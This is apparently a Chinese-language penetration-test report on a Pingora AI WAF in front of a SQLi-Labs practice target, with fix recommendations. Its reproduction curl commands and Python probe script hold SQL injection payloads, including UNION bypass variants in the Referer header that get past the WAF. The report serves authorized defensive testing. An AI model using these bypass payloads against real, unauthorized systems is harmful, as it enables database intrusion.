# WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.140.172/sql/sql/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-10
- 测试环境：SQLi-Labs 靶场，前置 Pingora AI WAF
- 说明：SQLi-Labs 本身按设计可注入，`id` 是练习入口，不作为漏洞发现；本报告只记录 WAF **当前仍未覆盖**的问题。

## 2. 结论

当前 WAF 仍存在以下未修复问题：

1. **URL 裸单引号 / 引号+空白放行**：`?id=1'`、`?id=1' `、`?id=1'\n` 均返回 200，并原样回显 MySQL 语法错误。
2. **Referer 的 UNION payload 仍可绕过**：Less-19 中 `union select` / `union all select` / `union/**/select` / 大写 `UNION SELECT` 均返回 200 并触发 SQL 报错。
3. **Cookie 正常值被误拦**：`uname=1`、`x=1`、`foo=bar` 等正常 Cookie 返回 403，而 `foo=abcd`、`PHPSESSID=abc123` 却放行，规则不可解释，会误伤正常业务。
4. **规则一致性不足**：同类请求判定不一致，且跨时间会变化，缺少稳定回归。

## 3. 环境

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| DB | MySQL >= 5.1，schema `security` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 靶场 | SQLi-Labs，Less-1..Less-22 |

## 4. 未修复问题明细

### 4.1 URL 单引号 / 引号+空白 → SQL 报错回显

| 请求 | 结果 |
| --- | --- |
| `GET /sql/sql/Less-1/?id=1` | 200 正常 |
| `GET /sql/sql/Less-1/?id=1'` | **200 + MySQL 报错** |
| `GET /sql/sql/Less-1/?id=1' `（空格） | **200 + MySQL 报错** |
| `GET /sql/sql/Less-1/?id=1'\n`（换行） | **200 + MySQL 报错** |

WAF 放行了裸单引号及单引号后的空白字符；应用把数据库错误原样返回，泄露数据库类型与语法信息。

### 4.2 Referer 的 UNION 仍可绕过（Less-19）

登录参数：`uname=Dumb&passwd=Dumb&submit=Submit`

| Referer | 结果 |
| --- | --- |
| `http://x/1' union select 1-- -` | **200 + MySQL 报错** |
| `http://x/1' union all select 1-- -` | **200 + MySQL 报错** |
| `http://x/1' union/**/select 1-- -` | **200 + MySQL 报错** |
| `http://x/1' UNION SELECT 1-- -` | **200 + MySQL 报错** |
| `http://x/1' or 1=1-- -`（对照） | 403 |

说明 Referer 头虽然被检查（`or` 已被拦），但 UNION 关键字组合、注释拆分、大小写变体仍能到达数据库并触发报错。

### 4.3 Cookie 正常值被误拦

| Cookie | 结果 |
| --- | --- |
| 无 Cookie | 200 |
| `uname=1` | **403** |
| `uname=Dumb` | **403** |
| `x=1` | **403** |
| `foo=bar` | **403** |
| `foo=abcd` | 200 |
| `PHPSESSID=abc123` | 200 |

同一类“正常 Cookie”出现互相矛盾的判定：`foo=bar` 被拦而 `foo=abcd` 放行，`x=1` 被拦而 `PHPSESSID=abc123` 放行。该规则会直接误伤正常请求（Less-20 在 `uname=1` 下已不可用）。

### 4.4 规则一致性

- 同类 Cookie 判定不一致（见 4.3），无法用统一规则解释。
- 同一 payload 在不同时间执行会出现不同结果，说明模型/规则在变化且缺少回归校验。
- 三个重复请求均稳定，说明问题不是瞬时抖动，而是规则本身的设计缺陷。

## 5. 复现命令

```bash
# 4.1 URL 单引号 / 空格 / 换行
curl -i -A "curl/8.22.0" "http://192.168.140.172/sql/sql/Less-1/?id=1%27"
curl -i -A "curl/8.22.0" "http://192.168.140.172/sql/sql/Less-1/?id=1%27%20"
curl -i -A "curl/8.22.0" "http://192.168.140.172/sql/sql/Less-1/?id=1%27%0a"

# 4.2 Referer UNION（Less-19）
curl -i -A "curl/8.22.0" -X POST \
  -d "uname=Dumb&passwd=Dumb&submit=Submit" \
  -H "Referer: http://x/1' union select 1-- -" \
  "http://192.168.140.172/sql/sql/Less-19/"

curl -i -A "curl/8.22.0" -X POST \
  -d "uname=Dumb&passwd=Dumb&submit=Submit" \
  -H "Referer: http://x/1' union/**/select 1-- -" \
  "http://192.168.140.172/sql/sql/Less-19/"

# 4.3 Cookie 误拦
curl -i -A "curl/8.22.0" -H "Cookie: uname=1" "http://192.168.140.172/sql/sql/Less-20/"
curl -i -A "curl/8.22.0" -H "Cookie: foo=bar" "http://192.168.140.172/sql/sql/Less-20/"
curl -i -A "curl/8.22.0" -H "Cookie: foo=abcd" "http://192.168.140.172/sql/sql/Less-20/"
```

## 6. 修复建议

1. **URL 单引号与空白**：单引号后跟空白/换行属于典型注入前缀，应统一拦截；同时应用层关闭详细 SQL 报错，统一错误页。
2. **Referer 检测归一化**：先统一大小写、去注释、还原空白，再做 UNION/关键字判定；`union/**/select`、`UNION SELECT` 不能漏。
3. **Cookie 规则收紧并去误杀**：不要按长度/字符随机判定；正常 Cookie（如 `uname=1`、`foo=bar`）必须放行，异常值才拦。
4. **建立回归用例集**：同一请求 × 多次执行 × 多种客户端特征，结果必须一致；模型/规则更新前跑回归。
5. **错误信息脱敏**：应用层关闭 `display_errors`，反代/WAF 层统一错误页，避免数据库信息泄露。

## 7. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/current_issues_probe.py` | 本报告全部用例的探测脚本（附录 A） |
| `report/current_issues_evidence.txt` / `.json` | 本次逐项结果（含 3 次一致性） |
| `report/cookie_matrix.txt` | Cookie 误拦矩阵原始记录 |
| `report/report.md` | 本报告 |

---

## 附录 A：探测脚本 `current_issues_probe.py`

```python
#!/usr/bin/env python3
"""Current WAF issues probe (2026-12-10 snapshot).

Covers only the issues that are still open:
  1. URL bare quote / quote+whitespace -> MySQL error disclosure
  2. Referer UNION payloads reach Less-19
  3. Benign Cookie values are inconsistently blocked
  4. Verdict consistency (3 runs per case)

Outputs: report/current_issues_evidence.txt / .json
"""
import json
import urllib.error
import urllib.request

BASE = "http://192.168.140.172"
OUT_TXT = "/root/Desktop/baji/report/current_issues_evidence.txt"
OUT_JSON = "/root/Desktop/baji/report/current_issues_evidence.json"
REPEAT = 3
UA = "curl/8.22.0"

LOGIN = dict(method="POST", path="/sql/sql/Less-19/",
             data="uname=Dumb&passwd=Dumb&submit=Submit")

CASES = [
    ("URL", "benign", dict(query="id=1")),
    ("URL", "quote", dict(query="id=1%27")),
    ("URL", "quote_space", dict(query="id=1%27%20")),
    ("URL", "quote_newline", dict(query="id=1%27%0a")),

    ("Cookie", "no_cookie", dict(path="/sql/sql/Less-20/")),
    ("Cookie", "uname_1", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=1"})),
    ("Cookie", "uname_Dumb", dict(path="/sql/sql/Less-20/", headers={"Cookie": "uname=Dumb"})),
    ("Cookie", "x_1", dict(path="/sql/sql/Less-20/", headers={"Cookie": "x=1"})),
    ("Cookie", "foo_bar", dict(path="/sql/sql/Less-20/", headers={"Cookie": "foo=bar"})),
    ("Cookie", "foo_abcd", dict(path="/sql/sql/Less-20/", headers={"Cookie": "foo=abcd"})),
    ("Cookie", "phpsessid", dict(path="/sql/sql/Less-20/", headers={"Cookie": "PHPSESSID=abc123"})),

    ("Referer", "union_select", dict(**LOGIN, headers={"Referer": "http://x/1' union select 1-- -"})),
    ("Referer", "union_all", dict(**LOGIN, headers={"Referer": "http://x/1' union all select 1-- -"})),
    ("Referer", "union_comment", dict(**LOGIN, headers={"Referer": "http://x/1' union/**/select 1-- -"})),
    ("Referer", "union_upper", dict(**LOGIN, headers={"Referer": "http://x/1' UNION SELECT 1-- -"})),
    ("Referer", "or_control", dict(**LOGIN, headers={"Referer": "http://x/1' or 1=1-- -"})),

    ("XFF", "classic", dict(query="id=1", headers={"X-Forwarded-For": "1' or 1=1-- -"})),
]


def do(method="GET", path="/sql/sql/Less-1/", query="", data=None, headers=None):
    url = BASE + path + (("?" + query) if query else "")
    hdrs = {"User-Agent": UA}
    if headers:
        hdrs.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def state_of(body, status):
    if "Request blocked by WAF" in body:
        return "403"
    if "You have an error in your SQL syntax" in body:
        return "200+SQLERR"
    return str(status)


def main():
    rows, lines = [], ["# Current WAF issues", ""]
    for group, name, kw in CASES:
        states = []
        for _ in range(REPEAT):
            st, body = do(**kw)
            states.append(state_of(body, st))
        consistent = len(set(states)) == 1
        rows.append({"group": group, "case": name, "states": states,
                     "consistent": consistent})
        line = f"{group:8} {name:14} {states[0]:12} " + ("stable" if consistent else f"FLAKY {states}")
        print(line)
        lines.append(line)
    with open(OUT_TXT, "w") as fh:
        fh.write("\n".join(lines) + "\n")
    with open(OUT_JSON, "w") as fh:
        json.dump(rows, fh, indent=2)
    print("\nwritten:", OUT_TXT)


if __name__ == "__main__":
    main()
```

## 附录 B：本次原始结果

```text
URL      benign         200          stable
URL      quote          200+SQLERR   stable
URL      quote_space    200+SQLERR   stable
URL      quote_newline  200+SQLERR   stable
Cookie   no_cookie      200          stable
Cookie   uname_1        403          stable
Cookie   uname_Dumb     403          stable
Cookie   x_1            403          stable
Cookie   foo_bar        403          stable
Cookie   foo_abcd       200          stable
Cookie   phpsessid      200          stable
Referer  union_select   200+SQLERR   stable
Referer  union_all      200+SQLERR   stable
Referer  union_comment  200+SQLERR   stable
Referer  union_upper    200+SQLERR   stable
Referer  or_control     403          stable
XFF      classic        403          stable
```